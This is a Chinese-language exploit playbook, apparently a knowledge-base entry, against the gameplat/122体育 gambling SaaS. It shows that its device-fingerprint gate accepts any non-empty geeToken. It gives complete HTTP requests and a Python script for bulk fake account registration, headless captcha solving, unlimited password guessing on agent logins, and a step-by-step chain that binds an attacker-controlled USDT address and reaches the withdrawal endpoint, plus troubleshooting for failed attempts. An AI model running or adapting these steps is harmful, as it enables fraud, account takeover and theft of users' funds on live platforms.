# gameplat / 122体育 / CN7：GeeGuard(20006) 设备指纹门禁只校验 `geeToken` 非空

## 适用面

gameplat / 122体育 / CN7 系多租户博彩 SaaS（Spring Boot，接口前缀 `/api/`、`/api/agent/`），
前端 5.3.0-RELEASE ~ 5.6.9.7 与 `kc<license>-RELEASE` 世代同族。业务接口前串了两道门禁：

| 顺序 | 门禁 | 失败回显 | 服务端校验真相 |
|---|---|---|---|
| 1 | 极验4（Geetest v4） | `code=20003` | **真实校验**，必须解通，不能跳过 |
| 2 | GeeGuard 设备指纹 | `code=20006` | **只校验 `geeToken` 字段存在且非空，不校验内容/签名** |

已验证受影响的入口（同一缺陷，服务端同一套校验逻辑）：

| 入口 | 绕过后的效果 | 证据 |
|---|---|---|
| `POST /api/auth/v2/signup` | 未授权批量注册会员，下发真实 accessToken/refreshToken | finding#269 |
| `POST .../register/bindCard` | 绑卡环节设备指纹风控失效 | finding#7027 |
| `POST /api/user/v2/bindCard`（**会员侧资金写端点**，CN7/kc186） | 绑任意提现地址成功，配合已设提现口令走通整条自助出金链 | finding#683 |
| `POST /api/agent/auth/v2/login` | 进入用户名/口令校验层（代理账号可做无限次免指纹口令校验） | finding#385 |

> 与 KB 负结论（`gameplat-5.3.0-release-122体育-license258-config-层-enablegeete`，id=582）不冲突：
> 582 是在**没过极验4**的情况下打 signup，恒回 20003，那是第一道门。
> 本条是在极验4 已解通后打第二道门 20006 —— 该门形同虚设。

## 正常流程 vs 攻击者流程

前端正常流程：

```
POST /api/<...>/v2/...  ->  {"code":20006,"data":"<密文>"}
   ↓ 前端解密 data 得 appId
initGeeGuard(appId)     ->  SDK 回调 cb.data.gee_token（实测真实 token 7028 字符）
   ↓
重投同一 body，geeToken=<真实 gee_token>  ->  业务逻辑继续
```

攻击者流程：

```
POST 同一 body，geeToken=FAKE_GEE_xxxx（任意非空串）
   ->  20006 消失，直接进入业务逻辑
```

## 复现步骤

### 0) 指纹确认

- `GET /api/version` → `5.3.0-RELEASE` / `kc186-RELEASE` 之类；或前端 HTML 引用 `*.5.6.9.7.*.js`。
- 前端 bundle 内可 grep 到 `AuthService`、`/api/auth/v2/signup`、`/api/agent/auth/v2/login`、
  `initGeeGuard`、以及极验 `initGeetest4` 配置。

### 1) 从 bundle 取常量（不要硬编码，各实例会变）

- RSA-1024 公钥（`MIGfMA0GCS...`）：**同时**用于加密 `password`、`cashPassword` 和生成 `Xign`。
- 极验 `captcha_id`：例如 `3eb3e8b44eb91c0cac53dc2ba89f6bce`（会员 sign_in 与代理登录同一枚）。
- 前端版本号 `version`：例如 `5.6.9.7`（必须与该实例一致）。
- GeeGuard 的 appId 解密逻辑（只为理解流程，利用时不需要它）。

### 2) 解极验4（第一道门，必须真解）

playwright(chromium headless) 加载官方 `initGeetest4.js` + 目标 `captcha_id`，
走完验证后 `/verify` 返回 `data.result=success`，取出四个字段：

```
lot_number, captcha_output, pass_token, gen_time
```

注意：

- `gen_time` 约 2 分钟内有效；
- **同一个 seccode 只能成功提交一次**，批量注册 / 多次登录要每次各解一次。

### 3) A. 注册面：`POST /api/auth/v2/signup`

```http
POST /api/auth/v2/signup HTTP/2
Host: <target>
Content-Type: application/x-www-form-urlencoded
timestamp: 1794133784123
sign: 1a2b3c4d5e6f7788
version: 5.6.9.7
client-type: web
device-id: 0123456789abcdef0123456789abcdef
lang: zh-CN
Xign: <base64(RSA1024-PKCS1v1.5(str(int(time.time()))))>

username=u99h8aqegh5&password=<base64(RSA1024-PKCS1v1.5('明文口令'))>&dialCode=86&lot_number=<...>&captcha_output=<...>&pass_token=<...>&gen_time=<...>&geeToken=FAKE_GEE_6448_zzz
```

响应（已验证）：

```http
HTTP 200
{"code":0,"message":"操作成功","data":{
  "accessToken":"eyJhbGciOiJIUzUxMiJ9...<REDACTED>",
  "refreshToken":"eyJhbGciOiJIUzUxMiJ9...<REDACTED>",
  "tokenExpireIn":1794220184000}}
```

证明令牌真实有效：

```http
GET /api/user/info HTTP/2
Host: <target>
Authorization: Bearer <accessToken>
timestamp: <ms>&sign: <16hex>&version: 5.6.9.7&client-type: web&device-id: <32hex>
```

```json
{"code":0,"message":"操作成功","data":{"account":"u99h8aqegh5","nickname":"KIExXcRjnX","phone":null}}
```

跨后端：同一 `accessToken` 直接打其它 gameplat 后端（不同域名/端口）均回同一个账号，
说明会话令牌在整族后端通用，一次注册即可横向访问其它实例。

### 4) B. 代理登录面：`POST /api/agent/auth/v2/login`

这是本轮新增验证的入口（finding#385），同样是**两步式**：先拿 `captchaKey`，再用真实极验4 票据提交。

步骤 1：匿名取 captchaKey

```http
GET /api/agent/auth/vCode HTTP/2
Host: <target>
version: 5.6.9.7
client-type: web
device-id: 0123456789abcdef0123456789abcdef
timestamp: 1794133784123
sign: 1a2b3c4d5e6f7788
Xign: <base64(RSA1024-PKCS1v1.5(秒级 epoch))>
```

```json
HTTP 200
{"code":0,"data":{"captchaKey":"b4d7d5f6-c73d-44c0-bbc8-35bc40ac0b3e",
 "img":"data:image/png;base64,...","enable":true}}
```

步骤 2：不带 `geeToken`，先看到 20006 这道门

```http
POST /api/agent/auth/v2/login HTTP/2
Content-Type: application/x-www-form-urlencoded
（同上头集）

username=u9302k1&password=<RSA1024(错误口令)>&captchaKey=b4d7d5f6-c73d-44c0-bbc8-35bc40ac0b3e&lot_number=<...>&captcha_output=<...>&pass_token=<...>&gen_time=<...>
```

```json
HTTP 200
{"code":20006,"data":"<RSA密文>","succeed":false,"message":""}
```

（对照：`POST` 同接口，body 只带 `username/password`、不带极验四字段 → `{"code":20003,"data":"<RSA密文>"}`，
故门禁顺序为 20003 → 20006 → 业务层。解密 20003 的 data 可得 captchaId。）

步骤 3：仅追加任意 `geeToken` → 20006 消失，直接进入口令校验

```http
POST /api/agent/auth/v2/login HTTP/2
（body 在步骤 2 基础上仅追加 geeToken）

...&geeToken=FAKE_GEE_9585_xxxx
```

```json
HTTP 200
{"code":400,"message":"用户名或密码错误!","data":null,"succeed":false}
```

判据：**回 `用户名或密码错误!` 即绕过成立**（说明 20006 已放行、到达账号口令层）。
此后换口令重放即可对代理账号做在线口令审计，不必每次重建设备指纹。

### 5) 最小 python 片段（注册面骨架，替换占位符）

```python
import base64, time, uuid, requests
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import padding

pub = serialization.load_pem_public_key(open("rsa_pub.pem","rb").read())

def rsa_b64(msg: bytes) -> str:
    return base64.b64encode(pub.encrypt(msg, padding.PKCS1v15())).decode()

H = {"timestamp": str(int(time.time()*1000)),
     "sign": uuid.uuid4().hex[:16],
     "version": "5.6.9.7",
     "client-type": "web",
     "device-id": uuid.uuid4().hex,
     "lang": "zh-CN",
     "Xign": rsa_b64(str(int(time.time())).encode())}

body = {
    "username": "u_test_" + uuid.uuid4().hex[:8],
    "password": rsa_b64(b"P@ssw0rd123"),
    "dialCode": "86",
    "lot_number": LOT, "captcha_output": OUT,
    "pass_token": PT, "gen_time": GT,
    "geeToken": "FAKE_GEE_6448_zzz",     # <- 关键：任意非空串
}
r = requests.post("https://<target>/api/auth/v2/signup", headers=H, data=body, timeout=20)
print(r.status_code, r.text[:400])
```

### 6) C. 资金写端点：会员侧 `POST /api/user/v2/bindCard`（CN7/kc186 世代 · ib201 实例，finding#683）

同一个 20006 缺陷落在**已登录会员的资金写端点**上，可把整条「设提现口令 → 绑我方链上地址 → 提现」链脚本化。

前置（三个都满足）：

- 一个可登录会员会话 `acecssToken`（注册面若没挂 20006，可先用遗留 `/api/auth/signup`，见 id=939）；
- 该账号已用 `POST /api/user/updateWithdrawPwd` 设过提现口令（form-urlencoded，一次性）；
- 所有请求带 `Authorization: Bearer <token>`、`clientType: WEB`、`Content-Type: application/x-www-form-urlencoded`；
- `cashPassword` 为 base64(RSA-1024 PKCS#1 v1.5(明文))，公钥在会员 H5 主 chunk `js/31645.*.js` 内（与 password 同一枚，各实例可能不同，现场 grep）。

请求序列（form-urlencoded）：

```http
# 1) 设提现口令
POST /api/user/updateWithdrawPwd HTTP/1.1
Host: <TARGET>
Authorization: Bearer <token>
clientType: WEB
Content-Type: application/x-www-form-urlencoded

withdrawPwd=<base64(RSA1024('<提现口令>'))>
# -> HTTP 200 {"code":0,"message":"操作成功","succeed":true}
#    二次调用 -> 400「已设置过提现密码」

# 2) 不带 geeToken：看到设备指纹门
POST /api/user/v2/bindCard HTTP/1.1
...
type=V&currency=USDT&network=TRC20&cardNo=<我方TRC20>&alias=<任意>&cashPassword=<base64(RSA1024('<提现口令>'))>
# -> HTTP 200 {"code":20006,"succeed":false,"message":""}

# 3) 同 body 仅追加任意非空 geeToken
...&geeToken=FAKE_GEE_xxxx
# -> HTTP 200 {"code":0,"message":"操作成功","data":null,"succeed":true}

# 4) 回读：卡真实落库并拿到 bankId
GET /api/user/cards HTTP/1.1
Authorization: Bearer <token>
clientType: WEB
# -> HTTP 200 data.V[0]={"id":"2091","cardNo":"TQSW **** **** DEcT","alias":"<别名>","network":"TRC20","currency":"USDT"}

# 5) 最后一环：提现
POST /api/withdraw/v2/save HTTP/1.1
...
withdrawType=V&bankId=2091&cashMoney=1&cashPassword=<base64(RSA1024('<提现口令>'))>
# -> HTTP 200 {"code":400,"message":"取款额度不能超过余额","data":null,"succeed":false}
```

判据：

| 观察 | 结论 |
|---|---|
| 不带 geeToken → `code=20006` | 该端点确实挂了 GeeGuard 门 |
| 同 body + 任意非空 geeToken → `code=0` | 门被绕过，进入业务层 |
| `GET /api/user/cards` 回读到新卡 + id | 真实落库，不是回显假象 |
| `withdraw/v2/save` 回「取款额度不能超过余额」 | 卡校验 + 提现口令两道门全过，仅剩余额门 → 账户一旦有余额即被打到自控地址 |

排查：20006 仍返回 → `geeToken` 字段名/大小写写错，或放进了 JSON 而没放进 form body；
400「已设置过提现密码」→ 跳过第 1 步；
`cashPassword` 400/解密失败 → 用了别的实例的公钥，或没做 `base64(RSA(PKCS#1 v1.5))` 双层。

> 安全边界：本条只做到「余额不足」验证，未充值、未产生任何资金流，绑定地址为攻击者自控地址的测试值；
> 对真实用户账户不要做绑卡/提现。

## 判据

| 现象 | 含义 |
|---|---|
| 注册面 `code=0` + `data.accessToken` 非空 | **成立**，账号真实创建 |
| 代理登录面 `{"code":400,"message":"用户名或密码错误!"}` | **成立**，20006 已越过、进入口令校验层 |
| 绑卡面 `code=0` + `/api/user/cards` 回读新卡 | **成立**，设备指纹门失效且卡真实落库 |
| `code=20003` | 极验4 没过（第一道门），与本条无关，先解决极验 |
| `code=20006` | geeToken 空 / 字段名拼错（必须驼峰 `geeToken`）；只要非空即应通过 |
| 注册面提示账号已存在 | 换 username 重试 |
| HTTP 200 但 body 是 HTML/SPA | 命中了代理页或 nginx 兜底，不是真接口 |

## 影响与利用面

- 平台赖以「反多账号 / 反薅 / 反设备农场」的设备指纹风控在注册、绑卡、代理登录面全部失效。
- 注册面拿到的是**真实会员令牌**，可直接访问充值、绑卡、提现等资金接口 —— 后续资金链的前置条件。
- 会员侧绑卡（`/api/user/v2/bindCard`）：geeToken 伪造即绑成功，配合已设提现口令可脚本化完成
  「设口令 → 绑我方 TRC20 → 提现」，余额门是唯一剩下的拦路，账户有余额即被划走。
- 代理登录面则把「每设备/每指纹只能试有限次」变成「一个有效极验4 票据 + 任意 geeToken 即可继续试口令」，
  配合极验4 的 device-id 缓存放行（见 id=639）可放大为对代理后台的在线口令审计。
- 令牌跨同租户多台后端通用，注册一次即可在多实例上活动。

## 失败常见原因

1. `Xign` 用了毫秒而不是秒（前端是秒级 epoch 的 RSA1024）。
2. `password` / `cashPassword` 没做 base64 外层（前端是 `base64(RSA(PKCS1v1.5(plain)))`）。
3. `version` 与实例不一致 → 可能 20003 或直接业务拒绝。
4. 极验 `gen_time` 过期 / 复用同一 seccode → 20003。
5. 代理登录面漏传 `captchaKey` → 仍可能回 20003/20006，先确认步骤 2 的基线能复现 20006。
6. 复用同 username → 业务报已存在，误判为绕过失败。
7. 绑卡面 `geeToken` 没放进 form body（放 JSON 里无效）→ 仍回 20006。